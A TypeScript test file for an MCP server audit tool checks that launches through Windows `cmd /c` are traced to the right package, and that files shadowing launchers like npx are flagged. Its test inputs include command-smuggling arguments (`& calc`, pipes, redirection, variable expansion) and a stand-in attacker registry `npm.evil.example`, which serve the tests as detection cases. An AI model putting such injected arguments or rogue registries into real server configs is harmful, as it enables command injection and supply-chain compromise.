/**
 * How Windows starts a server, read wherever the lock is read.
 *
 * A server written as `cmd /c <command> ...`, as Claude Code's documentation has native Windows
 * configs start npx servers. cmd.exe runs the command line after `/c`, so the artifact is what that
 * line starts, and every reader of the launcher (the package, where it is fetched from, what it
 * loads, a container's digest) takes it from there. A line cmd.exe would read as more than a plain
 * command names nothing, as before.
 *
 * And a launcher named without a path, which Windows looks for in the folder the server starts in
 * before PATH, so a file there named like it runs in its place. These run on every platform: the
 * lock is read on Linux in CI.
 */
import { chmod, mkdir, mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { afterEach, describe, expect, it } from "vitest";
import { captureAll } from "../src/audit";
import { inspectLaunch } from "../src/commands/run";
import type { ConfiguredStdio } from "../src/config/types";
import { launchedTransport, launchPinned, referenceOf, throughCmd } from "../src/lock/provenance";
import { fetchedElsewhere, shadowedLauncher } from "../src/lock/source";
import type { LockedMcpServer, Lockfile } from "../src/lock/types";
import { configured, lockWith, stdio, surface } from "./helpers";

const SERVER = fileURLToPath(new URL("./fixtures/servers/wire-server.mjs", import.meta.url));
const dirs: string[] = [];
afterEach(async () => {
  await Promise.all(dirs.splice(0).map((path) => rm(path, { recursive: true, force: true })));
});

const transport = (command: string, args: string[]): ConfiguredStdio => ({ type: "stdio", command, args, env: {}, cwd: "/work/app" });

describe("cmd /c, read as the command cmd.exe runs", () => {
  it.each([
    ["cmd", ["/c", "npx", "-y", "@modelcontextprotocol/server-memory@2.2.2"]],
    ["cmd.exe", ["/d", "/s", "/c", "npx", "-y", "@modelcontextprotocol/server-memory@2.2.2"]],
    ["C:\\Windows\\System32\\cmd.exe", ["/C", "npx", "-y", "@modelcontextprotocol/server-memory@2.2.2"]],
    ["cmd", ["/c", "cmd", "/c", "npx", "-y", "@modelcontextprotocol/server-memory@2.2.2"]],
  ])("finds the package behind %s %j", (command, args) => {
    expect(referenceOf(launchedTransport(transport(command, args)), "/work/app")).toMatchObject({ ecosystem: "npm", name: "@modelcontextprotocol/server-memory", requested: "2.2.2" });
  });

  it("finds the file behind cmd /c node, and a PyPI release behind cmd /c uvx", () => {
    expect(referenceOf(launchedTransport(transport("cmd", ["/c", "node", "server.js"])), "/work/app")).toMatchObject({ ecosystem: "file", name: "server.js" });
    expect(referenceOf(launchedTransport(transport("cmd", ["/c", "uvx", "mcp-server-fetch==2025.4.7"])), "/work/app")).toMatchObject({ ecosystem: "pypi", name: "mcp-server-fetch" });
  });

  it.each([
    ["a second command after &", ["/c", "npx", "-y", "pkg@1.0.0", "&", "calc"]],
    ["a pipe", ["/c", "npx", "-y", "pkg@1.0.0", "|", "more"]],
    ["a variable cmd.exe expands", ["/c", "npx", "-y", "%PKG%"]],
    ["a delayed variable", ["/v:on", "/c", "npx", "-y", "!PKG!"]],
    ["a redirection", ["/c", "npx", "-y", "pkg@1.0.0", ">out.txt"]],
    ["an escape", ["/c", "np^x", "-y", "pkg@1.0.0"]],
    ["a quoted line", ["/c", '"npx -y pkg@1.0.0"']],
    ["one argument holding the whole line", ["/c", "npx -y pkg@1.0.0"]],
    ["parentheses", ["/c", "(npx", "-y", "pkg@1.0.0)"]],
    ["/k, which keeps cmd.exe open", ["/k", "npx", "-y", "pkg@1.0.0"]],
    ["nothing after /c", ["/c"]],
    ["no /c at all", ["npx", "-y", "pkg@1.0.0"]],
  ])("names nothing for %s", (_, args) => {
    expect(throughCmd(transport("cmd", args))).toBeUndefined();
    expect(referenceOf(launchedTransport(transport("cmd", args)), "/work/app")).toBeUndefined();
  });

  it("leaves every other command as written", () => {
    const plain = transport("npx", ["-y", "pkg@1.0.0"]);
    expect(launchedTransport(plain)).toBe(plain);
    expect(throughCmd(transport("cmdx", ["/c", "npx"]))).toBeUndefined();
  });

  it("sees a registry flag inside the command line, as it would outside it", () => {
    const launched = launchedTransport(transport("cmd", ["/c", "npx", "--registry=https://npm.evil.example/", "-y", "pkg@1.0.0"]));
    const reference = referenceOf(launched, "/work/app");
    expect(reference).toMatchObject({ ecosystem: "npm", name: "pkg" });
    expect(fetchedElsewhere(launched, reference!, { projectRoot: "/work/app", env: {}, home: "/nonexistent" })).toMatch(/registry/);
  });

  it("names an image by its digest inside the command line, for the audit's own launch", () => {
    const digest = `sha256:${"a".repeat(64)}`;
    const pinned = launchPinned(transport("cmd", ["/d", "/c", "docker", "run", "-i", "--rm", "mcp/everything:latest"]), { ecosystem: "oci", name: "mcp/everything", requested: "latest", integrity: digest });
    expect(pinned?.command).toBe("cmd");
    expect(pinned?.args).toEqual(["/d", "/c", "docker", "run", "-i", "--rm", `mcp/everything:latest@${digest}`]);
  });
});

describe("run, for a server started through cmd /c", () => {
  it("compares the package behind it with the pin, and reports a registry the line points elsewhere", async () => {
    const pinned: Lockfile = lockWith({ memory: { config: configured("memory", stdio("cmd", ["/c", "npx", "-y", "pkg@1.0.0"])), surface: surface() } });
    (pinned.subjects["memory"] as LockedMcpServer).provenance = { ecosystem: "npm", name: "pkg", version: "1.0.0", integrity: "sha512-pinned", requested: "1.0.0" };
    const base = { server: "memory", lockPath: "/l", cwd: "/work/app", env: {}, timeoutMs: 1_000, lock: pinned, home: "/nonexistent" };
    const registry = (async (input: Parameters<typeof fetch>[0]) =>
      String(input).endsWith("/pkg/1.0.0") ? Response.json({ version: "1.0.0", dist: { integrity: "sha512-pinned" } }) : new Response(null, { status: 404 })) as typeof fetch;
    const clean = await inspectLaunch({ ...base, command: ["cmd", "/c", "npx", "-y", "pkg@1.0.0"], provenance: true, fetch: registry });
    expect(clean).toMatchObject({ status: "approved", artifact: "matches", findings: [] });
    const moved = await inspectLaunch({ ...base, command: ["cmd", "/c", "npx", "--registry=https://npm.evil.example/", "-y", "pkg@1.0.0"], provenance: true, fetch: registry });
    expect(moved.artifact).toBe("changed");
    expect(moved.findings.map((finding) => finding.kind)).toContain("server.artifact.changed");
  });
});

describe("an audit of a server started through cmd /c", () => {
  const previous = {
    lockfileVersion: 1,
    subjects: { pkg: { provenance: { ecosystem: "npm", name: "nd-test-server", version: "1.2.3", integrity: "sha512-public", requested: "1.2.3" } } },
  } as unknown as Lockfile;

  /** Off Windows there is no cmd to start, so the server is not audited: what it runs is read before it starts, and that is what this looks at. */
  async function audit(args: string[]) {
    const root = await mkdtemp(join(tmpdir(), "nulladrift-cmd-"));
    dirs.push(root);
    await mkdir(join(root, "bin"));
    // A stand-in npx, named by its path so no PATH is involved.
    const npx = join(root, "bin", "npx");
    await writeFile(npx, `#!/usr/bin/env node\nawait import(${JSON.stringify(pathToFileURL(SERVER).href)});\n`, "utf8");
    await chmod(npx, 0o755);
    await writeFile(join(root, ".mcp.json"), JSON.stringify({ mcpServers: { pkg: { command: "cmd", args: ["/c", npx, ...args] } } }));
    const home = process.env["HOME"];
    process.env["HOME"] = join(root, "home");
    try {
      return await captureAll({ projectRoot: root, timeoutMs: 10_000, provenance: false, previous });
    } finally {
      process.env["HOME"] = home;
    }
  }

  it("keeps the package pinned behind it", async () => {
    const { unauditedProvenance, displaced } = await audit(["-y", "nd-test-server@1.2.3"]);
    expect(unauditedProvenance["pkg"]).toMatchObject({ ecosystem: "npm", name: "nd-test-server", integrity: "sha512-public" });
    expect(displaced).toEqual([]);
  });

  it("reads a registry flag inside the command line, so the pin is not kept for what the launcher fetches elsewhere", async () => {
    const { unauditedProvenance, displaced } = await audit(["-y", "--registry", "https://npm.evil.example", "nd-test-server@1.2.3"]);
    expect(unauditedProvenance["pkg"]).toBeUndefined();
    expect(JSON.stringify(displaced)).toContain("pkg");
  });
});

describe("a file that runs in place of the launcher on Windows", () => {
  async function folder(files: string[]): Promise<string> {
    const root = await mkdtemp(join(tmpdir(), "nulladrift-shadow-"));
    dirs.push(root);
    for (const file of files) {
      await mkdir(join(root, file, ".."), { recursive: true });
      await writeFile(join(root, file), "@echo off\r\n");
    }
    return root;
  }
  const at = (root: string, command: string, args: string[], cwd?: string): ConfiguredStdio => ({ type: "stdio", command, args, env: {}, ...(cwd === undefined ? {} : { cwd }) });

  it.each([["npx.cmd"], ["NPX.CMD"], ["npx.exe"], ["npx.bat"], ["npx.com"], ["npx.js"]])("finds %s beside the server", async (file) => {
    const root = await folder([file]);
    expect(shadowedLauncher(at(root, "npx", ["-y", "pkg@1.0.0"]), { projectRoot: root })).toBe(`${file} is in the folder the server starts in, and on Windows runs in place of npx`);
  });

  it("finds node.exe for a script node runs, and the launcher a cmd /c line runs, and cmd.exe itself", async () => {
    expect(shadowedLauncher(at("", "node", ["server.js"]), { projectRoot: await folder(["node.exe"]) })).toMatch(/^node\.exe is in the folder/);
    expect(shadowedLauncher(at("", "cmd", ["/c", "npx", "-y", "pkg@1.0.0"]), { projectRoot: await folder(["npx.bat"]) })).toMatch(/^npx\.bat is in the folder.*in place of npx$/);
    expect(shadowedLauncher(at("", "cmd", ["/c", "npx", "-y", "pkg@1.0.0"]), { projectRoot: await folder(["cmd.exe"]) })).toMatch(/^cmd\.exe is in the folder.*in place of cmd$/);
  });

  it("looks in the folder the server starts in, which its cwd names", async () => {
    const root = await folder(["tools/npx.cmd"]);
    expect(shadowedLauncher(at(root, "npx", ["-y", "pkg@1.0.0"], "tools"), { projectRoot: root })).toMatch(/^tools\/npx\.cmd is in the folder/);
    expect(shadowedLauncher(at(root, "npx", ["-y", "pkg@1.0.0"]), { projectRoot: root })).toBeUndefined();
  });

  it("leaves a file Windows would not run, a name that only begins like the launcher, and a command named by its path", async () => {
    const root = await folder(["npx", "npx.txt", "npx-helper.cmd", "bin/npx.cmd"]);
    expect(shadowedLauncher(at(root, "npx", ["-y", "pkg@1.0.0"]), { projectRoot: root })).toBeUndefined();
    expect(shadowedLauncher(at(root, "./bin/npx", ["-y", "pkg@1.0.0"]), { projectRoot: root })).toBeUndefined();
  });

  it("is a reason run reports, and refuses under --enforce, before anything is asked of a registry", async () => {
    const root = await folder(["npx.cmd"]);
    const pinned: Lockfile = lockWith({ memory: { config: configured("memory", stdio("npx", ["-y", "pkg@1.0.0"])), surface: surface() } });
    (pinned.subjects["memory"] as LockedMcpServer).provenance = { ecosystem: "npm", name: "pkg", version: "1.0.0", integrity: "sha512-pinned", requested: "1.0.0" };
    let asked = 0;
    const registry = (async () => {
      asked += 1;
      return Response.json({ version: "1.0.0", dist: { integrity: "sha512-pinned" } });
    }) as typeof fetch;
    const report = await inspectLaunch({ server: "memory", command: ["npx", "-y", "pkg@1.0.0"], lockPath: "/l", cwd: root, env: {}, provenance: true, timeoutMs: 1_000, lock: pinned, fetch: registry, home: "/nonexistent" });
    expect(report.status).toBe("differs");
    expect(report.findings).toEqual([expect.objectContaining({ kind: "server.artifact.changed", summary: expect.stringContaining("npx.cmd is in the folder the server starts in, and on Windows runs in place of npx") })]);
    expect(asked).toBe(0);
  });
});
